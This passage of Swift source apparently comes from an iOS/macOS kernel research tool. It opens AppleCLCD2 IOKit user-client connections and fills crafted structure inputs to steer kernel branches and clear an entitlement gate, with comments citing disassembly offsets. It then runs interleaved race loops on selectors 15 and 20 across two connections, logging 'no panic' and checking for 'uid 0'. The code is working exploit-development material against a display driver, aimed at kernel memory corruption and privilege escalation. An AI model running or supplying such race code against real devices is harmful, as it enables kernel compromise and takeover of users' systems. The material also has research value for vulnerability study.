        for (sel, si, st, soc, sos, scalars) in steps {
            let (kr, out) = imfCall(sel: sel, si: si, st: st, soc: soc, sos: sos, inScalars: scalars)
            if sel == 4, out.first != nil { token = out[0] }
            if sel == 8, out.count >= 2 {
                dispW = UInt32(truncatingIfNeeded: out[0])
                dispH = UInt32(truncatingIfNeeded: out[1])
            }
            lines.append(String(format: "  sel %-2d -> 0x%08x out=%#x,%#x",
                                sel, UInt32(bitPattern: kr), out.first ?? 0, out.count > 1 ? out[1] : 0))
        }
        func imfSel5Fill(_ variant: Int) -> [UInt8] {
            var s = [UInt8](repeating: 0, count: 0x6e0)
            func putU32(_ off: Int, _ v: UInt32) {
                guard off + 4 <= s.count else { return }
                s[off] = UInt8(v & 0xff); s[off + 1] = UInt8((v >> 8) & 0xff)
                s[off + 2] = UInt8((v >> 16) & 0xff); s[off + 3] = UInt8((v >> 24) & 0xff)
            }
            func putU64(_ off: Int, _ v: UInt64) {
                for i in 0..<8 { s[off + i] = UInt8((v >> (8 * i)) & 0xff) }
            }
            putU64(0, token)
            putU32(8, dispW)
            putU32(12, dispH)
            putU32(0x98, UInt32(truncatingIfNeeded: token)) // [O] shim+0x5a0 reads w1 @ struct+0x98
            s[0x351] = 0 // [O] tbz at 0x8ebecb8: bit clear → main CLCD path @ 0xebed1c
            if variant >= 1 { putU32(0, UInt32(truncatingIfNeeded: token)) }
            if variant >= 2 {
                s[0x3f2] = 0 // clear gain-map entitlement gate (client @ 0x9ac9278)
            }
            if variant >= 3 {
                // Sub-structs referenced at +0x9c/+0xac/+0x10c/+0x432 [O] 0x8ebeda8..
                for off in [0x9c, 0xac, 0x10c, 0x432, 0x442] { putU32(off, 0) }
            }
            return s
        }
        func probeSel5(_ label: String, chaseSel15: Bool = false) {
            for v in 0...4 {
                var sIn = imfSel5Fill(v)
                if v == 4 { sIn[0x351] = 1 } // [O] opposite branch @ 0x8ebecb8
                var out = [UInt64](repeating: 0, count: 1)
                var soCnt: UInt32 = 0
                var stoCnt = 0
                var emptyIn = [UInt64]()
                let kr = sIn.withUnsafeBytes { src -> Int32 in
                    call(conn, 5, emptyIn, 0, src.baseAddress!, 0x6e0, &out, &soCnt, nil, &stoCnt)
                }
                lines.append(String(format: "  sel 5 %@ v%d -> 0x%08x", label, v, UInt32(bitPattern: kr)))
                if chaseSel15 && kr == 0 {
                    let (k15, o15) = imfCall(sel: 15, si: 2, st: 0, soc: 1, sos: 0,
                                               inScalars: [token, 0])
                    lines.append(String(format: "    → immediate sel15 -> 0x%08x out=%#x",
                                        UInt32(bitPattern: k15), o15.first ?? 0))
                }
            }
        }
        lines.append("  --- sel 5 before provider setup ---")
        probeSel5("pre", chaseSel15: true)
        let tailSteps: [(UInt32, UInt32, Int, UInt32, Int, [UInt64])] = [
            (18, 0, 0, 1, 0, []), (25, 0, 0, 1, 0, []),
            (16, 1, 0, 0, 0, [1]), (19, 1, 0, 0, 0, [1]),
            (24, 0, 0, 0, 0x10, []), (27, 0, 0, 0, 0xc0c, []),
            (17, 0, 0xc0c, 0, 0, []),
        ]
        for (sel, si, st, soc, sos, scalars) in tailSteps {
            let (kr, out) = imfCall(sel: sel, si: si, st: st, soc: soc, sos: sos, inScalars: scalars)
            lines.append(String(format: "  sel %-2d -> 0x%08x out=%#x,%#x",
                                sel, UInt32(bitPattern: kr), out.first ?? 0, out.count > 1 ? out[1] : 0))
        }
        lines.append("  --- sel 5 after provider setup ---")
        probeSel5("post")
        for pair in [(token, UInt64(0)), (0, 0), (1, 0)] as [(UInt64, UInt64)] {
            let (kr, out) = imfCall(sel: 15, si: 2, st: 0, soc: 1, sos: 0, inScalars: [pair.0, pair.1])
            lines.append(String(format: "  sel 15 w0=%#x w1=%#x -> 0x%08x out=%#x",
                                pair.0, pair.1, UInt32(bitPattern: kr), out.first ?? 0))
        }
        let (kr20, _) = imfCall(sel: 20, si: 2, st: 0, soc: 0, sos: 0, inScalars: [token, 0])
        lines.append(String(format: "  sel 20 -> 0x%08x", UInt32(bitPattern: kr20)))
        if getuid() == 0 { lines.insert("*** uid 0 ***", at: 1) }
        return lines.joined(separator: "\n") + "\n"
    }

    /// Lightweight IMF race: two connections, interleaved sel 15/20 with table-exact shapes.
    private func cmdIMFRace(args: [String]) -> String {
        let iters = max(Int(args.first ?? "200") ?? 200, 1)
        let name = args.count > 1 ? args[1] : "AppleCLCD2"
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "imfrace: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "imfrace: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCM, to: CMFn.self)

        func openConn() -> UInt32? {
            guard let dict = ioMatch(name) else { return nil }
            let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
            if svc == 0 { return nil }
            for t: UInt32 in 0...3 {
                var c: UInt32 = 0
                if ioOpen(svc, task, t, &c) == 0 && c != 0 { return c }
            }
            return nil
        }
        guard let c1 = openConn(), let c2 = openConn() else {
            return "imfrace: cannot open two \(name) connections\n"
        }
        defer { _ = ioClose(c1); _ = ioClose(c2) }

        func imfQuickSetup(_ conn: UInt32) -> UInt64 {
            var token: UInt64 = 0
            var w: UInt32 = 0
            var h: UInt32 = 0
            func step(_ sel: UInt32, _ si: UInt32, _ st: Int, _ soc: UInt32, _ sos: Int) -> [UInt64] {
                var input = [UInt64](repeating: 0, count: max(Int(si), 1))
                var out = [UInt64](repeating: 0, count: max(Int(soc), 1))
                var soCnt = soc
                var stoCnt = sos
                _ = call(conn, sel, input, si, nil, st, &out, &soCnt, nil, &stoCnt)
                return out
            }
            token = step(4, 0, 0, 1, 0).first ?? 0
            _ = step(7, 0, 0, 1, 0)
            let wh = step(8, 0, 0, 2, 0)
            if wh.count >= 2 { w = UInt32(truncatingIfNeeded: wh[0]); h = UInt32(truncatingIfNeeded: wh[1]) }
            var s5 = [UInt8](repeating: 0, count: 0x6e0)
            for i in 0..<8 { s5[i] = UInt8((token >> (8 * i)) & 0xff) }
            s5[8] = UInt8(w & 0xff); s5[9] = UInt8((w >> 8) & 0xff)
            s5[12] = UInt8(h & 0xff); s5[13] = UInt8((h >> 8) & 0xff)
            var emptyIn = [UInt64]()
            var out = [UInt64](repeating: 0, count: 1)
            var soCnt: UInt32 = 0
            var stoCnt = 0
            _ = s5.withUnsafeBytes { src in
                call(conn, 5, emptyIn, 0, src.baseAddress!, 0x6e0, &out, &soCnt, nil, &stoCnt)
            }
            _ = step(18, 0, 0, 1, 0)
            _ = step(25, 0, 0, 1, 0)
            return token
        }
        let tok1 = imfQuickSetup(c1)
        let tok2 = imfQuickSetup(c2)

        var ok15 = 0, ok20 = 0, err = 0, lastKr: UInt32 = 0
        let sel15: (UInt32, UInt64) -> Int32 = { conn, tok in
            var input: [UInt64] = [tok, 0]
            var out = [UInt64](repeating: 0, count: 1)
            var soCnt: UInt32 = 1
            var stoCnt = 0
            return call(conn, 15, input, 2, nil, 0, &out, &soCnt, nil, &stoCnt)
        }
        let sel20: (UInt32, UInt64) -> Int32 = { conn, tok in
            var input: [UInt64] = [tok, 0]
            var out = [UInt64](repeating: 0, count: 1)
            var soCnt: UInt32 = 0
            var stoCnt = 0
            return call(conn, 20, input, 2, nil, 0, &out, &soCnt, nil, &stoCnt)
        }
        for _ in 0..<iters {
            let a = sel15(c1, tok1); let b = sel20(c2, tok2)
            let c = sel15(c2, tok2); let d = sel20(c1, tok1)
            if UInt32(bitPattern: a) == 0 { ok15 += 1 } else { err += 1; lastKr = UInt32(bitPattern: a) }
            if UInt32(bitPattern: c) == 0 { ok15 += 1 } else { err += 1; lastKr = UInt32(bitPattern: c) }
            if UInt32(bitPattern: b) == 0 { ok20 += 1 } else if UInt32(bitPattern: b) != 0xe00002bc {
                err += 1; lastKr = UInt32(bitPattern: b)
            }
            if UInt32(bitPattern: d) == 0 { ok20 += 1 } else if UInt32(bitPattern: d) != 0xe00002bc {
                err += 1; lastKr = UInt32(bitPattern: d)
            }
        }
        return String(format: """
            imfrace: %d iters, tok1=%#x tok2=%#x, sel15/20 interleave
              sel15 success (kr=0): %d
              sel20 success (kr=0): %d
              other errors: %d (last=0x%08x)
              uid=%d — survived (no panic this window)
            """, iters, tok1, tok2, ok15, ok20, err, lastKr, getuid())
    }

    /// 112459-focused race: never poison sel 5 with variants 1–4 or post-tail calls.
    /// Each round reopens two connections, runs 4/7/8 + one sel 5 (v0 fill), then interleaved sel 15.
    private func cmdIMFRace5(args: [String]) -> String {
        let iters = max(Int(args.first ?? "500") ?? 500, 1)
        let name = args.count > 1 ? args[1] : "AppleCLCD2"
        let bursts = max(Int(args.count > 2 ? args[2] : "4") ?? 4, 1)
        let deadline = Date().addingTimeInterval(min(Double(args.count > 3 ? Int(args[3]) ?? 90 : 90), 600))

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "imfrace5: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "imfrace5: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCM, to: CMFn.self)

        func openConn() -> UInt32? {
            guard let dict = ioMatch(name) else { return nil }
            let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
            if svc == 0 { return nil }
            for t: UInt32 in 0...3 {
                var c: UInt32 = 0
                if ioOpen(svc, task, t, &c) == 0 && c != 0 { return c }
            }
            return nil
        }

        func fillSel5V0(token: UInt64, w: UInt32, h: UInt32) -> [UInt8] {
            var s = [UInt8](repeating: 0, count: 0x6e0)
            for i in 0..<8 { s[i] = UInt8((token >> (8 * i)) & 0xff) }
            s[8] = UInt8(w & 0xff); s[9] = UInt8((w >> 8) & 0xff)
            s[10] = UInt8((w >> 16) & 0xff); s[11] = UInt8((w >> 24) & 0xff)
            s[12] = UInt8(h & 0xff); s[13] = UInt8((h >> 8) & 0xff)
            s[14] = UInt8((h >> 16) & 0xff); s[15] = UInt8((h >> 24) & 0xff)
            let tok32 = UInt32(truncatingIfNeeded: token)
            s[0x98] = UInt8(tok32 & 0xff); s[0x99] = UInt8((tok32 >> 8) & 0xff)
            s[0x9a] = UInt8((tok32 >> 16) & 0xff); s[0x9b] = UInt8((tok32 >> 24) & 0xff)
            s[0x351] = 0
            return s
        }

        /// 4→7→8→sel5 v0 once. Returns (token, sel5 kr).
        func minimal478Sel5(_ conn: UInt32) -> (UInt64, Int32) {
            var token: UInt64 = 0
            var w: UInt32 = 0
            var h: UInt32 = 0
            func step(_ sel: UInt32, _ si: UInt32, _ st: Int, _ soc: UInt32, _ sos: Int) -> [UInt64] {
                var input = [UInt64](repeating: 0, count: max(Int(si), 1))
                var out = [UInt64](repeating: 0, count: max(Int(soc), 1))
                var soCnt = soc
                var stoCnt = sos
                _ = call(conn, sel, input, si, nil, st, &out, &soCnt, nil, &stoCnt)
                return out
            }
            token = step(4, 0, 0, 1, 0).first ?? 0
            _ = step(7, 0, 0, 1, 0)
            let wh = step(8, 0, 0, 2, 0)
            if wh.count >= 2 {
                w = UInt32(truncatingIfNeeded: wh[0])
                h = UInt32(truncatingIfNeeded: wh[1])
            }
            let s5 = fillSel5V0(token: token, w: w, h: h)
            var emptyIn = [UInt64]()
            var out = [UInt64](repeating: 0, count: 1)
            var soCnt: UInt32 = 0
            var stoCnt = 0
            let kr = s5.withUnsafeBytes { src -> Int32 in
                call(conn, 5, emptyIn, 0, src.baseAddress!, 0x6e0, &out, &soCnt, nil, &stoCnt)
            }
            return (token, kr)
        }

        func sel15(_ conn: UInt32, _ token: UInt64) -> Int32 {
            var input: [UInt64] = [token, 0]
            var out = [UInt64](repeating: 0, count: 1)
            var soCnt: UInt32 = 1
            var stoCnt = 0
            return call(conn, 15, input, 2, nil, 0, &out, &soCnt, nil, &stoCnt)
        }

        var rounds = 0
        var sel5ok = 0, sel5fail = 0
        var sel15ok = 0
        var krHist: [UInt32: Int] = [:]
        var firstSel15OkRound: Int?

        while rounds < iters && Date() < deadline {
            guard let c1 = openConn(), let c2 = openConn() else {
                return "imfrace5: cannot open two \(name) connections (round \(rounds))\n"
            }
            let (tok1, k5a) = minimal478Sel5(c1)
            let (tok2, k5b) = minimal478Sel5(c2)
            if k5a == 0 { sel5ok += 1 } else { sel5fail += 1 }
            if k5b == 0 { sel5ok += 1 } else { sel5fail += 1 }

            for _ in 0..<bursts {
                for (c, tok, k5) in [(c1, tok1, k5a), (c2, tok2, k5b)] where k5 == 0 {
                    let kr = sel15(c, tok)
                    let u = UInt32(bitPattern: kr)
                    krHist[u, default: 0] += 1
                    if kr == 0 {
                        sel15ok += 1
                        if firstSel15OkRound == nil { firstSel15OkRound = rounds }
                    }
                }
            }
            _ = ioClose(c1)
            _ = ioClose(c2)
            rounds += 1
        }

        let hist = krHist.sorted { $0.key < $1.key }
            .map { String(format: "0x%08x=%d", $0.key, $0.value) }
            .joined(separator: " ")
        var lines = [
            "imfrace5: \(rounds) round(s), \(name), bursts/round=\(bursts)",
            "  sel5 ok/fail: \(sel5ok)/\(sel5fail)",
            "  sel15 ok: \(sel15ok)",
            "  sel15 kr histogram: \(hist.isEmpty ? "(none)" : hist)",
        ]
        if let r = firstSel15OkRound {
            lines.append("  first sel15 success at round \(r)")
        }
        if getuid() == 0 { lines.insert("*** uid 0 ***", at: 1) }
        lines.append("  uid=\(getuid()) — survived (no panic this window)")
        return lines.joined(separator: "\n") + "\n"
    }

    /// imfrace5 + table-exact bridge selectors (20/6/12) after sel5=0, then sel15.
    /// Optional 5th arg: profile `all` (default), `12`, `tail12`, `tail20`, `tail1912`, …
    private func cmdIMFRace5b(args: [String]) -> String {
        let iters = max(Int(args.first ?? "500") ?? 500, 1)
        let name = args.count > 1 ? args[1] : "AppleCLCD2"
        let bursts = max(Int(args.count > 2 ? args[2] : "4") ?? 4, 1)
        let deadline = Date().addingTimeInterval(min(Double(args.count > 3 ? Int(args[3]) ?? 90 : 90), 600))
        let profile = args.count > 4 ? args[4].lowercased() : "all"

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "imfrace5b: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "imfrace5b: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCM, to: CMFn.self)

        func openConn() -> UInt32? {
            guard let dict = ioMatch(name) else { return nil }
            let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
            if svc == 0 { return nil }
            for t: UInt32 in 0...3 {
                var c: UInt32 = 0
                if ioOpen(svc, task, t, &c) == 0 && c != 0 { return c }
            }
            return nil
        }

        func fillSel5V0(token: UInt64, w: UInt32, h: UInt32) -> [UInt8] {
            var s = [UInt8](repeating: 0, count: 0x6e0)
            for i in 0..<8 { s[i] = UInt8((token >> (8 * i)) & 0xff) }
            s[8] = UInt8(w & 0xff); s[9] = UInt8((w >> 8) & 0xff)
            s[10] = UInt8((w >> 16) & 0xff); s[11] = UInt8((w >> 24) & 0xff)
            s[12] = UInt8(h & 0xff); s[13] = UInt8((h >> 8) & 0xff)
            s[14] = UInt8((h >> 16) & 0xff); s[15] = UInt8((h >> 24) & 0xff)
            let tok32 = UInt32(truncatingIfNeeded: token)
            s[0x98] = UInt8(tok32 & 0xff); s[0x99] = UInt8((tok32 >> 8) & 0xff)
            s[0x9a] = UInt8((tok32 >> 16) & 0xff); s[0x9b] = UInt8((tok32 >> 24) & 0xff)
            s[0x351] = 0
            return s
        }

        struct ConnState {
            let conn: UInt32
            let token: UInt64
            let w: UInt32
            let h: UInt32
            let sel5kr: Int32
        }

        func minimal478Sel5(_ conn: UInt32) -> (UInt64, UInt32, UInt32, Int32) {
            var token: UInt64 = 0
            var w: UInt32 = 0
            var h: UInt32 = 0
            func step(_ sel: UInt32, _ si: UInt32, _ st: Int, _ soc: UInt32, _ sos: Int) -> [UInt64] {
                var input = [UInt64](repeating: 0, count: max(Int(si), 1))
                var out = [UInt64](repeating: 0, count: max(Int(soc), 1))
                var soCnt = soc
                var stoCnt = sos
                _ = call(conn, sel, input, si, nil, st, &out, &soCnt, nil, &stoCnt)
                return out
            }
            token = step(4, 0, 0, 1, 0).first ?? 0
            _ = step(7, 0, 0, 1, 0)
            let wh = step(8, 0, 0, 2, 0)
            if wh.count >= 2 {
                w = UInt32(truncatingIfNeeded: wh[0])
                h = UInt32(truncatingIfNeeded: wh[1])
            }
            let s5 = fillSel5V0(token: token, w: w, h: h)
            var emptyIn = [UInt64]()
            var out = [UInt64](repeating: 0, count: 1)
            var soCnt: UInt32 = 0
            var stoCnt = 0
            let kr = s5.withUnsafeBytes { src -> Int32 in
                call(conn, 5, emptyIn, 0, src.baseAddress!, 0x6e0, &out, &soCnt, nil, &stoCnt)
            }
            return (token, w, h, kr)
        }

        func callScalars(_ conn: UInt32, _ sel: UInt32, _ si: UInt32, _ soc: UInt32,
                         _ scalars: [UInt64]) -> Int32 {
            var input = [UInt64](repeating: 0, count: max(Int(si), 1))
            for (i, v) in scalars.prefix(Int(si)).enumerated() { input[i] = v }
            var out = [UInt64](repeating: 0, count: max(Int(soc), 1))
            var soCnt = soc
            var stoCnt = 0
            return call(conn, sel, input, si, nil, 0, &out, &soCnt, nil, &stoCnt)
        }

        func bridgeOrder(round: Int) -> [UInt32] {
            switch profile {
            case "20", "tail20": return [20]
            case "612": return [6, 12]
            case "12", "tail12": return [12]
            case "tail1912": return [12, 20]
            case "rotate":
                let orders: [[UInt32]] = [
                    [20, 6, 12], [20, 12, 6], [6, 12, 20], [12, 20, 6],
                ]
                return orders[round % orders.count]
            default: return [20, 6, 12]
            }
        }

        func usesLightTail(_ p: String) -> Bool {
            p == "tail12" || p == "tail20" || p == "tail1912" || p == "tailall"
        }

        func imfStep(_ conn: UInt32, sel: UInt32, si: UInt32, soc: UInt32) -> Int32 {
            var input = [UInt64](repeating: 0, count: max(Int(si), 1))
            var out = [UInt64](repeating: 0, count: max(Int(soc), 1))
            var soCnt = soc
            var stoCnt = 0
            return call(conn, sel, input, si, nil, 0, &out, &soCnt, nil, &stoCnt)
        }

        func runLightTail(_ conn: UInt32, tailOk: inout [UInt32: Int],
                          tailHist: inout [UInt32: [UInt32: Int]]) {
            for sel: UInt32 in [18, 25] {
                let kr = imfStep(conn, sel: sel, si: 0, soc: 1)
                let u = UInt32(bitPattern: kr)
                tailHist[sel, default: [:]][u, default: 0] += 1
                if kr == 0 { tailOk[sel, default: 0] += 1 }
            }
            if profile == "tail1912" {
                let kr = callScalars(conn, 19, 1, 0, [1])
                let u = UInt32(bitPattern: kr)
                tailHist[19, default: [:]][u, default: 0] += 1
                if kr == 0 { tailOk[19, default: 0] += 1 }
            }
        }

        func runBridges(_ st: ConnState, round: Int, bridgeOk: inout [UInt32: Int],
                        bridgeHist: inout [UInt32: [UInt32: Int]]) {
            let tok = st.token
            for sel in bridgeOrder(round: round) {
                let kr: Int32
                switch sel {
                case 20:
                    kr = callScalars(st.conn, 20, 2, 0, [tok, 0])
                case 6:
                    // Table pin uses si=3, zeros; token/w,h path never returned [O clcdfuzz].
                    kr = callScalars(st.conn, 6, 3, 0, [0, 0, 0])
                case 12:
                    kr = callScalars(st.conn, 12, 1, 0, [0])
                default:
                    continue
                }
                let u = UInt32(bitPattern: kr)
                bridgeHist[sel, default: [:]][u, default: 0] += 1
                if kr == 0 { bridgeOk[sel, default: 0] += 1 }
            }
        }

        func sel15(_ conn: UInt32, _ token: UInt64, w1: UInt64) -> Int32 {
            var input: [UInt64] = [token, w1]
            var out = [UInt64](repeating: 0, count: 1)
            var soCnt: UInt32 = 1
            var stoCnt = 0
            return call(conn, 15, input, 2, nil, 0, &out, &soCnt, nil, &stoCnt)
        }

        var rounds = 0
        var sel5ok = 0, sel5fail = 0
        var sel15ok = 0
        var krHist: [UInt32: Int] = [:]
        var bridgeOk: [UInt32: Int] = [:]
        var bridgeHist: [UInt32: [UInt32: Int]] = [:]
        var tailOk: [UInt32: Int] = [:]
        var tailHist: [UInt32: [UInt32: Int]] = [:]
        var firstSel15OkRound: Int?
        var sel15BurstIdx = 0

        while rounds < iters && Date() < deadline {
            guard let c1 = openConn(), let c2 = openConn() else {
                return "imfrace5b: cannot open two \(name) connections (round \(rounds))\n"
            }
            let (tok1, w1, h1, k5a) = minimal478Sel5(c1)
            let (tok2, w2, h2, k5b) = minimal478Sel5(c2)
            if k5a == 0 { sel5ok += 1 } else { sel5fail += 1 }
            if k5b == 0 { sel5ok += 1 } else { sel5fail += 1 }

            let states = [
                ConnState(conn: c1, token: tok1, w: w1, h: h1, sel5kr: k5a),
                ConnState(conn: c2, token: tok2, w: w2, h: h2, sel5kr: k5b),
            ]

            for _ in 0..<bursts {
                for st in states where st.sel5kr == 0 {
                    if usesLightTail(profile) {
                        runLightTail(st.conn, tailOk: &tailOk, tailHist: &tailHist)
                    }
                    runBridges(st, round: rounds, bridgeOk: &bridgeOk, bridgeHist: &bridgeHist)
                    let w1: UInt64 = (sel15BurstIdx & 1) == 0 ? 0 : 1
                    let kr = sel15(st.conn, st.token, w1: w1)
                    sel15BurstIdx += 1
                    let u = UInt32(bitPattern: kr)
                    krHist[u, default: 0] += 1
                    if kr == 0 {
                        sel15ok += 1
                        if firstSel15OkRound == nil { firstSel15OkRound = rounds }
                    }
                }
            }
            _ = ioClose(c1)
            _ = ioClose(c2)
            rounds += 1
        }

        let hist = krHist.sorted { $0.key < $1.key }
            .map { String(format: "0x%08x=%d", $0.key, $0.value) }
            .joined(separator: " ")
        func bridgeSummary(_ sel: UInt32) -> String {
            let ok = bridgeOk[sel] ?? 0
            let h = bridgeHist[sel]?.sorted { $0.key < $1.key }
                .map { String(format: "0x%08x=%d", $0.key, $0.value) }
                .joined(separator: " ") ?? "(none)"
            return "  bridge sel\(sel) ok=\(ok) kr: \(h)"
        }
        func tailSummary(_ sel: UInt32) -> String {
            let ok = tailOk[sel] ?? 0
            let h = tailHist[sel]?.sorted { $0.key < $1.key }
                .map { String(format: "0x%08x=%d", $0.key, $0.value) }
                .joined(separator: " ") ?? "(none)"
            return "  tail sel\(sel) ok=\(ok) kr: \(h)"
        }
        var lines = [
            "imfrace5b: \(rounds) round(s), \(name), bursts/round=\(bursts), profile=\(profile)",
            "  sel5 ok/fail: \(sel5ok)/\(sel5fail)",
        ]
        if usesLightTail(profile) {
            lines.append(tailSummary(18))
            lines.append(tailSummary(25))
            if profile == "tail1912" { lines.append(tailSummary(19)) }
        }
        lines += [
            bridgeSummary(20),
            bridgeSummary(6),
            bridgeSummary(12),
            "  sel15 ok: \(sel15ok)",
            "  sel15 kr histogram: \(hist.isEmpty ? "(none)" : hist)",
        ]
        if let r = firstSel15OkRound {
            lines.append("  first sel15 success at round \(r)")
        }
        if getuid() == 0 { lines.insert("*** uid 0 ***", at: 1) }
        lines.append("  uid=\(getuid()) — survived (no panic this window)")
        return lines.joined(separator: "\n") + "\n"
    }

    private func ioExactMethodProbe(service: String, label: String,
                                    probes: [(Int, Int, Int, Int, Int)]) -> String {
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "\(label): dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "\(label): dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCM, to: CMFn.self)

        guard let dict = ioMatch(service) else {
            return "\(label): IOServiceMatching(\(service)) failed\n"
        }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "\(label): service not present\n" }
        var conn: UInt32 = 0
        var usedType: UInt32 = 0
        var opened = false
        for t: UInt32 in 0...3 {
            conn = 0
            if ioOpen(svc, task, t, &conn) == 0 && conn != 0 {
                usedType = t; opened = true; break
            }
        }
        if !opened { return "\(label): cannot open \(service) (t0..t3)\n" }

        var lines = ["\(label): \(service) type \(usedType) — \(probes.count) exact-size selectors"]
        for (sel, si, st, soc, sos) in probes {
            var input = [UInt64](repeating: 0, count: max(si, 1))
            var sIn = [UInt8](repeating: 0, count: max(st, 1))
            var sOut = [UInt8](repeating: 0, count: max(sos, 1))
            var out = [UInt64](repeating: 0, count: max(soc, 1))
            var soCnt: UInt32 = UInt32(soc)
            var stoCnt = sos
            let kr = sIn.withUnsafeBytes { src -> Int32 in
                sOut.withUnsafeMutableBytes { dst -> Int32 in
                    call(conn, UInt32(sel), input, UInt32(si),
                         st > 0 ? src.baseAddress! : nil, st, &out, &soCnt,
                         sos > 0 ? dst.baseAddress! : nil, &stoCnt)
                }
            }
            lines.append(String(format: "  sel %-2d st_in=%#x st_out=%#x -> 0x%08x",
                                sel, st, sos, UInt32(bitPattern: kr)))
        }
        _ = ioClose(conn)
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - ioscensus (enumerate every app-openable IOKit user client)
    //
    // The "exactly four services" ledger line came from a candidate *list*, not
    // a census: the IOHID find (STATUS 123) proved a class the list never named
    // was app-reachable. So the ledger is an artifact of what was tried, not a
    // property of the platform. This fixes that.  `IOServiceMatching("IOService")`
    // matches every instance in the registry; we walk them, try
    // `IOServiceOpen(type 0..3)` on each, and report the (class, type) pairs that
